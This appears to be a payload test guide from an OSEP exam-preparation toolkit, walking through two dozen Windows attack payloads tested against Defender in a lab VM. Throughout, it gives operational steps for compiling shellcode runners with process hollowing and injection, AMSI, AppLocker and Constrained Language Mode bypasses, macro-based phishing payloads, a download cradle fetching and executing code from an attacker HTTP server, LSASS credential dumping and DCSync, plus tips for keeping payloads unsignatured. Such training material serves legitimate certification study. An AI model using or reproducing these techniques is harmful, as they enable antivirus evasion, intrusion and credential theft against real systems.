# Payload Test Guide

Test every payload one at a time. Mark result, revert VM snapshot,
move to next. Assumes you've completed §1–§4 of the main `README.md`.

**Before starting:** on Kali, generate a fresh shellcode and a random
encryption key **per test** — the defaults in the source files are in
public training material and may be signatured.

```bash
# Random 1-byte XOR key:
python3 -c "import secrets; print(hex(secrets.randbits(8) | 1))"
# e.g. 0x7a  — use in the encoder AND in the runner's xorKey

# Random AES password:
python3 -c "import secrets; print(secrets.token_urlsafe(16))"
# e.g. k9x2HjPqM-v4WnRs  — use in aes_encoder.py -p "..."
```

**Snapshot routine:** revert to `clean-defender-on` → test ONE payload
→ log result → revert → next. Don't chain tests (one detection trains
Defender's behaviour engine for the next).

---

## Test matrix

| #   | Payload                                             | OSEP Topic             | Defender Expected | Priority |
| --- | --------------------------------------------------- | ---------------------- | ----------------- | -------- |
| 1   | `shellcode_runners/01_basic_runner.cs`              | Baseline               | CAUGHT            | Low      |
| 2   | `shellcode_runners/02_evasion_runner.cs`            | ETW+AMSI patch         | Marginal          | Medium   |
| 3   | `shellcode_runners/03_process_injection.cs`         | Remote injection       | Marginal          | Medium   |
| 4   | `shellcode_runners/04_process_hollowing.cs`         | **Hollowing + XOR**    | PASS              | **HIGH** |
| 5   | `shellcode_runners/05_aes_process_hollowing.cs`     | **Hollowing + AES**    | PASS              | **HIGH** |
| 6   | `shellcode_runners/06_aes_basic_runner.cs`          | AES + VirtualAlloc     | Usually PASS      | Medium   |
| 7   | `shellcode_runners/ps_aes_runner.ps1`               | PS reflective load     | PASS (with bypass)| HIGH     |
| 8   | `amsi_bypasses/01_amsi_initfailed.ps1`              | AMSI bypass            | PASS              | **HIGH** |
| 9   | `amsi_bypasses/02_amsi_context.ps1`                 | AMSI variant           | PASS              | Medium   |
| 10  | `amsi_bypasses/03_amsi_patch.ps1`                   | AMSI patch             | PASS              | HIGH     |
| 11  | `applocker_bypass/applocker_installutil.cs`         | AppLocker LOLBAS       | PASS              | **HIGH** |
| 12  | `applocker_bypass/applocker_regasm.cs`              | AppLocker LOLBAS       | PASS              | Medium   |
| 13  | `applocker_bypass/applocker_msbuild.csproj`         | AppLocker LOLBAS       | PASS              | HIGH     |
| 14  | `applocker_bypass/applocker_wmic.xsl`               | AppLocker XSL          | PASS (Win10 only) | Medium   |
| 15  | `powershell_runners/ps_runner_cradle.ps1`           | Staging cradle         | PASS              | HIGH     |
| 16  | `powershell_runners/ps_runner_reflection.ps1`       | Reflective loader      | PASS              | HIGH     |
| 17  | `powershell_runners/ps_runner_clm_bypass.cs`        | CLM bypass             | PASS              | **HIGH** |
| 18  | `powershell_runners/clm_bypass_msbuild.csproj`      | CLM + AppLocker        | PASS              | HIGH     |
| 19  | `powershell_runners/clm_bypass_installutil.cs`      | CLM + AppLocker        | PASS              | Medium   |
| 20  | `vba_macros/vba_runner_basic.vba`                   | Office macro baseline  | CAUGHT            | Low      |
| 21  | `vba_macros/vba_runner_aes.vba`                     | Office AES macro       | PASS              | HIGH     |
| 22  | `vba_macros/vba_runner_wmi_dechain.vba`             | Parent de-chain        | PASS              | HIGH     |
| 23  | `ad_tools/ps_mimikatz_lsass.ps1`                    | LSASS dump             | Usually CAUGHT    | Medium   |
| 24  | `ad_tools/ps_dcsync.ps1`                            | DCSync                 | Marginal          | Medium   |

**Columns:**

- **Defender Expected**: fresh Win10 22H2 with signatures updated,
  sample submission OFF. Submission ON cuts pass rate ~50%.
- **Priority**: OSEP exam likelihood. HIGH = expect to use it.

---

## Pre-test checklist (every test)

```
[ ] VM reverted to clean-defender-on snapshot
[ ] Defender ON  (Settings → Virus & threat protection)
[ ] Automatic sample submission OFF
[ ] Cloud-delivered protection ON    ← matches OSEP lab
[ ] Real-time protection ON
[ ] Fresh random key for this test
[ ] Fresh Adaptix shellcode (don't reuse)
[ ] Listener reachable from Windows (curl test)
```

Note Defender version in your log:
```powershell
Get-MpComputerStatus | Select AntivirusSignatureVersion, AMEngineVersion
```

---

## Test 1 — `01_basic_runner.cs`

**What:** `VirtualAlloc` + `CreateThread`, no encryption. Baseline.

**Prep (payload-shell):**
```bash
cp /payloads/shellcode_runners/01_basic_runner.cs /tmp/test01.cs
# Replace the buf[] array with raw shellcode bytes (no encoding)
compile-cs /tmp/test01.cs /output/test01.exe
```

**Run:** double-click `test01.exe` on Windows.

**Expected:** Caught instantly — "Threat found" toast.

**If it runs anyway:** your test environment is misconfigured
(exclusion active, Defender off, old signatures). Fix before continuing.

**OSEP:** proves baseline. Never ship anything this naked.

---

## Test 2 — `02_evasion_runner.cs`

**What:** XOR shellcode + in-process patches to `AmsiScanBuffer` and
`EtwEventWrite` before execution.

**Prep:**
```bash
KEY=0x7a
encode-shellcode xor /input/agent.bin $KEY
# In 02_evasion_runner.cs: paste XOR array into encryptedBuf, set xorKey = 0x7a
compile-cs /tmp/test02.cs /output/test02.exe
```

**Expected:** Passes, or caught on the known patch byte sequence.

**If caught:** the `C3` patch byte at offset 0 is signatured. Use
Test 4 or 5 instead. You can also add a `Thread.Sleep(20000)` before
the patch — delayed execution sometimes wins.

**OSEP:** shows you understand managed-code AMSI/ETW patching. Keep
in your back pocket; not your primary.

---

## Test 3 — `03_process_injection.cs`

**What:** XOR shellcode injected into a remote process via
`OpenProcess` → `VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread`.

**Prep:**
```bash
encode-shellcode xor /input/agent.bin 0x7a
# Edit: encryptedBuf + xorKey, and set targetProcess = "explorer.exe"
compile-cs /tmp/test03.cs /output/test03.exe
```

**Run:**
```cmd
start explorer.exe
test03.exe
```

**Expected:** Callback. Beacon inside explorer.exe. In Adaptix:
`getpid` → explorer's PID.

**If caught:** `CreateRemoteThread` cross-process pattern is EDR bait.
Works on vanilla Defender but not CrowdStrike/SentinelOne. Go to Test 4.

**OSEP:** classic primitive, pairs with token stealing for lateral.

---

## Test 4 — `04_process_hollowing.cs` ⭐

**What:** Spawn suspended `svchost.exe` → hollow it → write shellcode
→ patch entry point → resume. Beacon appears as a legit svchost child.

**This is your main OSEP runner.**

**Prep:**
```bash
# Fresh shellcode:
# Adaptix client → Generate → agent.bin → move to docker/payload-input/
encode-shellcode xor /input/agent.bin 0x7a
# Edit 04_process_hollowing.cs: encryptedBuf + xorKey
compile-cs /payloads/shellcode_runners/04_process_hollowing.cs
```

**Run:** double-click `04_process_hollowing.exe`.

**Expected:**
- Console flashes with status lines
- Callback in ~5 seconds
- `ps` in agent: beacon shows as `svchost.exe`
- `getpid`: child PID of `services.exe`

**If caught:** random key per test — the published `0xfa` is
burned. Try 0x13, 0x5d, 0xa7, whatever. AES variant (Test 5) if
still caught.

**OSEP:** stable sessions, legit-looking process tree, reliably
beats Defender with a fresh key.

---

## Test 5 — `05_aes_process_hollowing.cs` ⭐

**What:** Test 4 but AES-256-CBC + PBKDF2-SHA256. Higher entropy,
no XOR loop for scanners to fingerprint.

**Single best runner for OSEP.**

**Prep:**
```bash
# Fresh password per test — generate in payload-shell:
PASS="$(python3 -c 'import secrets; print(secrets.token_urlsafe(16))')"
echo "Password for this test: $PASS"

# Fresh Adaptix shellcode:
encode-shellcode aes /input/agent.bin "$PASS"
# Output prints: aesPassword, aesSalt, aesIV, encryptedShellcode
# Paste ALL FOUR into 05_aes_process_hollowing.cs
compile-cs /payloads/shellcode_runners/05_aes_process_hollowing.cs
```

**Run:** double-click.

**Expected:**
- Status: "Decrypting shellcode..." → "Decrypted: N bytes"
- Callback in ~5s
- Beacon as svchost child

**If caught pre-execution:** AV caught the pattern statically. The
Rfc2898 import is normal-looking — usually it's the `VirtualAlloc` +
`PAGE_EXECUTE_READWRITE` combo. Try the PowerShell version
(Test 7) as fallback.

**If "Padding is invalid":** your 4 pasted values don't match
encoder output. One byte wrong = this error. Copy-paste carefully.

**OSEP:** Best on-disk evasion in the kit. Use this as your primary.

---

## Test 6 — `06_aes_basic_runner.cs`

**What:** AES-encrypted shellcode + simple `VirtualAlloc` + `CreateThread`.
Faster to set up than hollowing; less stealthy.

**Prep:** same as Test 5 but edit `06_aes_basic_runner.cs`.

**Run:** double-click.

**Expected:** Console prints decrypt steps, callback arrives. Beacon
runs inside the runner's own process (not hollowed).

**If caught:** move to Test 5 (hollowing).

**OSEP:** good when you need a quick test with AES but don't care
about process masquerading.

---

## Test 7 — `ps_aes_runner.ps1`

**What:** PowerShell reflective AES loader. No disk EXE — runs
shellcode directly in a PS process.

**Prep:**
```bash
# AES-encode shellcode for PowerShell output:
cd /payloads/encoders
python3 aes_encoder.py /input/agent.bin -p "$PASS" -o powershell
# Copy the PS byte-array output into ps_aes_runner.ps1 at the marked spot
```

Transfer `ps_aes_runner.ps1` to Windows.

**Run on Windows:**
```powershell
# CRITICAL ORDER: AMSI bypass FIRST, then payload
# Paste an AMSI bypass from Test 8/10
. .\01_amsi_initfailed.ps1   # or inline it

# Now the real payload
powershell -ep bypass -nop -f ps_aes_runner.ps1
```

**Expected:** Callback, beacon runs inside powershell.exe.

**Without the AMSI bypass first:** AMSI scans the entire script at
parse time → caught before execution.

**OSEP:** primary PS runner. Pair with AMSI bypass every time.

---

## Test 8 — `amsi_bypasses/01_amsi_initfailed.ps1`

**What:** Reflection-based AMSI disable via `amsiInitFailed = $true`
patch. Classic technique, obfuscated here to dodge the signature.

**Prep:** no encoding needed — just test the bypass itself.

**Run on Windows:**
```powershell
# Start a PowerShell session and verify AMSI catches bad strings BEFORE bypass:
'amsiutils'
# → "This script contains malicious content" — AMSI is working

# Now paste the bypass contents
. .\01_amsi_initfailed.ps1

# Re-test:
'amsiutils'
# → just prints the string, no block = AMSI bypassed in this session
```

**Expected:** Test string "amsiutils" prints without error after bypass.

**If caught (bypass itself triggers AMSI):** the obfuscation was
signatured. Variants: change variable names, use string concat with
reversed fragments, or move to Test 9/10.

**OSEP:** run this first in ANY PowerShell session before loading
real payloads. Sometimes you'll need to re-run (session resets it).

---

## Test 9 — `02_amsi_context.ps1`

**What:** AMSI bypass via `AmsiContext` structure corruption — zeros
out the context pointer so AMSI can't initialize.

**Prep:** none.

**Run:** same test pattern as Test 8.

**Expected:** "amsiutils" prints after running. Works on Win10; less
reliable on Win11.

**OSEP:** backup if Test 8 gets caught.

---

## Test 10 — `03_amsi_patch.ps1`

**What:** In-memory patch of `AmsiScanBuffer` via reflection. Doesn't
touch `amsiInitFailed` — goes straight to the function itself.

**Prep:** none.

**Run:** same as Test 8.

**Expected:** "amsiutils" prints. Most reliable of the three because
it doesn't rely on AMSI internal state.

**If caught:** the patch byte pattern is a signature. Change the
pattern bytes (the source has them hardcoded — try the alternative
commented-out sequence).

**OSEP:** the technique examiners expect you to know. Understand
WHAT it does, not just how to paste it.

---

## Test 11 — `applocker_bypass/applocker_installutil.cs` ⭐

**What:** DLL that runs shellcode when invoked via `InstallUtil.exe`
(a signed Microsoft binary AppLocker allows by default).

**Prep:**
```bash
# Edit applocker_installutil.cs: paste shellcode into the array
# (use AES-encoded shellcode and the decoder stub from 06_aes_basic_runner.cs)

# Compile as library, not exe:
cd /work
mcs -target:library -platform:x64 -unsafe -out:/output/runner.dll \
    /payloads/applocker_bypass/applocker_installutil.cs
```

**Run on Windows (assuming AppLocker blocks unsigned EXEs):**
```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U runner.dll
```

**Expected:** Callback. AppLocker allows InstallUtil (signed MS), so
the DLL's code executes through it.

**Verify AppLocker is blocking EXEs:** try just running the DLL as
an EXE first — should be blocked.

**OSEP:** one of the most important bypasses. Know this cold.

---

## Test 12 — `applocker_regasm.cs`

**What:** Same concept as Test 11, but via `RegAsm.exe`. Useful when
InstallUtil is explicitly blocked.

**Run:**
```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U runner.dll
```

**OSEP:** backup LOLBAS.

---

## Test 13 — `applocker_msbuild.csproj` ⭐

**What:** MSBuild project file that contains inline C# task —
MSBuild compiles + executes on demand. No DLL on disk.

**Prep:** edit the `.csproj`, paste encoded shellcode into the
`<Code>` section.

**Transfer** just the `.csproj` to Windows.

**Run:**
```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe runner.csproj
```

**Expected:** Callback. No compiled binary at all — just a project
file, which AppLocker typically doesn't policy-check.

**OSEP:** **most flexible** AppLocker bypass. Know this thoroughly —
it appears in most OSEP exam scenarios.

---

## Test 14 — `applocker_wmic.xsl`

**What:** XSL stylesheet that executes JScript/VBScript via
`wmic os get /format:runner.xsl`. wmic is retired in Win11 but still
present in Win10.

**Prep:** edit the XSL, embed your staging logic (download cradle +
IEX typically).

**Run:**
```cmd
wmic os get /format:"C:\path\to\runner.xsl"
```

**Expected:** Callback.

**Not available on Win11 22H2+:** wmic was removed. Verify with
`where wmic` on the target before relying on this.

**OSEP:** handy for Win10 / Server 2019 targets. Note the OS
restriction in your report.

---

## Test 15 — `ps_runner_cradle.ps1`

**What:** Download cradle — one-liner that pulls a larger staged
payload from your Kali HTTP server and IEX's it.

**Prep:**
```bash
# On Kali, host a staged payload (e.g., ps_aes_runner.ps1 with
# shellcode embedded) on the payload-output Python HTTP server.
# Edit ps_runner_cradle.ps1: set $url = "http://192.168.56.10:8080/staged.ps1"
```

**Run on Windows:**
```powershell
# Apply AMSI bypass first (Test 8 or 10), then:
. .\ps_runner_cradle.ps1
```

**Expected:** Cradle fetches staged PS from Kali, IEX runs it,
callback arrives.

**Watch for:** IEX is THE single most scrutinized pattern in
PowerShell. Even a simple cradle triggers events in AMSI + ETW +
Script Block Logging. The bypass needs to be in place before the
IEX call.

**OSEP:** minimal-footprint initial access. Key use case: you've
got ONE command-execution primitive and need to bootstrap to a full
beacon.

---

## Test 16 — `ps_runner_reflection.ps1`

**What:** Reflective assembly loader — bytes of a .NET DLL embedded
in the script, loaded with `[Reflection.Assembly]::Load()`, never
touches disk.

**Prep:**
```bash
# Compile a .NET runner to DLL:
compile-cs /payloads/shellcode_runners/06_aes_basic_runner.cs \
           /output/runner.dll
# Actually target:library:
mcs -target:library -platform:x64 -unsafe \
    /payloads/shellcode_runners/06_aes_basic_runner.cs \
    -out:/output/runner.dll

# Base64 it:
base64 -w0 /output/runner.dll > /output/runner.b64
# Paste content of runner.b64 into ps_runner_reflection.ps1 at the
# $base64Dll = "..." spot
```

**Run on Windows:** AMSI bypass first, then run the script.

**Expected:** Script reflectively loads DLL, invokes it, callback.

**OSEP:** more stealth than IEX cradle. Preferred for second-stage.

---

## Test 17 — `ps_runner_clm_bypass.cs` ⭐

**What:** C# binary that bypasses PowerShell Constrained Language
Mode (CLM) by spawning PS inside its own AppDomain with FullLanguage
forced.

**Prep:**
```bash
compile-cs /payloads/powershell_runners/ps_runner_clm_bypass.cs
```

**Prereq for testing:** enable CLM on the test VM first:
```powershell
[Environment]::SetEnvironmentVariable('__PSLockdownPolicy', '4', 'Machine')
# Reboot VM, now regular powershell.exe is in CLM
powershell   # verify: $ExecutionContext.SessionState.LanguageMode → ConstrainedLanguage
```

**Run:** `ps_runner_clm_bypass.exe <your-ps-command>`

**Expected:** PS command runs in FullLanguage mode, succeeds where
regular PS would fail.

**Cleanup:** remove env var, reboot, snapshot.

**OSEP:** CLM bypass is a core OSEP topic. This is THE technique.

---

## Test 18 — `clm_bypass_msbuild.csproj`

**What:** CLM bypass delivered via MSBuild — combines Test 13 with
Test 17. No EXE needed, runs under MSBuild.exe parent.

**Run:**
```cmd
MSBuild.exe clm_bypass_msbuild.csproj
```

**Expected:** MSBuild compiles + executes inline, CLM bypassed.

**OSEP:** gold standard — bypasses AppLocker AND CLM in one shot.

---

## Test 19 — `clm_bypass_installutil.cs`

**What:** CLM bypass delivered via InstallUtil. Alternative when
MSBuild is blocked.

**Run:** same pattern as Test 11 but with the CLM-bypass DLL.

**OSEP:** fallback to Test 18.

---

## Test 20 — `vba_runner_basic.vba`

**What:** baseline Office macro with unencrypted shellcode.

**Prep:** paste raw shellcode bytes into the VBA byte array.

**Run:** paste into a `.docm` file's module, save, open, allow macros.

**Expected:** caught immediately by Defender.

**OSEP:** baseline only.

---

## Test 21 — `vba_runner_aes.vba` ⭐

**What:** AES-encrypted shellcode via COM-exposed .NET crypto.

**Prep:**
```bash
# AES-encode for VBA output:
python3 /payloads/encoders/aes_encoder.py /input/agent.bin -p "$PASS" -o vba
# Copy VBA array + crypto params into vba_runner_aes.vba
```

**Run:** save in `.docm`, deliver to Windows, open, allow macros.

**Expected:** Callback. Beacon runs inside `winword.exe` (unless
de-chained).

**Watch for:** Protected View on downloaded docs. Mark the file as
trusted / run from Desktop to bypass.

**OSEP:** phishing delivery primary payload.

---

## Test 22 — `vba_runner_wmi_dechain.vba` ⭐

**What:** VBA that spawns its payload via WMI `Win32_Process.Create`
— parent process becomes `WmiPrvSE.exe`, not Word. Breaks the
`winword.exe → child.exe` detection heuristic.

**Prep:** same AES encoding as Test 21.

**Run:** paste into `.docm`, save, open.

**Expected:** Callback from `WmiPrvSE.exe` child, NOT from
`winword.exe`. Verify with `getpid` / `ps` in agent.

**OSEP:** defeat parent-child heuristics. This technique shows up in
exam scenarios.

---

## Test 23 — `ad_tools/ps_mimikatz_lsass.ps1`

**What:** Invoke-Mimikatz PowerShell wrapper — dumps creds from LSASS.

**Prep:** download latest Invoke-Mimikatz, embed into the script
(instructions in the file header).

**Run:** AMSI bypass first, then:
```powershell
powershell -ep bypass -c "IEX (gc .\ps_mimikatz_lsass.ps1 -Raw)"
```

**Expected:** **Usually caught.** Mimikatz strings are the single
most-signatured set of bytes in all of Windows. Even with AMSI
bypass, memory-scanning catches it post-load.

**Do this instead:** use the Extension-Kit `logonpasswords` BOF.
```
logonpasswords
```
BOF runs in the beacon process — nothing on disk, no PS logging, no
LSASS-scanner process tree.

**OSEP:** know the PS method exists, USE the BOF. Score hinges on
the dump succeeding, not on the method.

---

## Test 24 — `ad_tools/ps_dcsync.ps1`

**What:** DCSync via PS (DSInternals or MSCertAudit pattern).

**Expected:** Marginal. PS DCSync calls `DsGetNCChanges` which
triggers event 4662 on the DC — observable, sometimes detected.

**Do this instead:** `dcsync corp.local DA` in Adaptix (BOF).

**OSEP:** same advice as Test 23 — know both, prefer the BOF.

---

## Results log template

Keep this in a text file or spreadsheet as you work through:

```
Test # | Date       | Defender Ver | Result  | Notes
-------+------------+--------------+---------+------------------------------
1      | 2026-XX-XX | 1.xxx.xxx.x  | CAUGHT  | as expected
2      | 2026-XX-XX | 1.xxx.xxx.x  | PASS    | works with 20s delay
3      | 2026-XX-XX | 1.xxx.xxx.x  | PASS    | explorer.exe target, stable
4      | 2026-XX-XX | 1.xxx.xxx.x  | PASS    | fresh XOR key 0x5d
5      | 2026-XX-XX | 1.xxx.xxx.x  | PASS    | best runner — stable, stealth
...
```

Bring this log into the exam. Knowing which tool works under which
conditions is half the game — you can't burn exam time rediscovering
that 01_basic gets caught.

---

## Cross-reference — what to reach for in each OSEP scenario

| Exam scenario                                 | First try                   | Fallback             |
| --------------------------------------------- | --------------------------- | -------------------- |
| Phishing doc delivery                         | Test 22 (WMI de-chain VBA)  | Test 21 (basic AES VBA) |
| Got PS execution only                         | Test 15 cradle → Test 5 beacon | Test 16 reflection |
| AppLocker + Defender                          | Test 13 (MSBuild)           | Test 11 (InstallUtil) |
| CLM active                                    | Test 18 (MSBuild+CLM)       | Test 17 (CLM alone)  |
| Need stable long-term beacon                  | Test 5 (AES hollowing)      | Test 4 (XOR hollowing) |
| Need to dump AD creds                         | Extension-Kit BOFs          | Test 23 (PS mimikatz) |
| Need to reach internal subnet from beacon     | Adaptix SOCKS (§6.2 README) | portfwd (§6.3)       |
| Need to expose attacker service to internal   | Adaptix reverse portfwd     | —                    |

This table is the fastest lookup on exam day. Practice each row until
it's muscle memory.
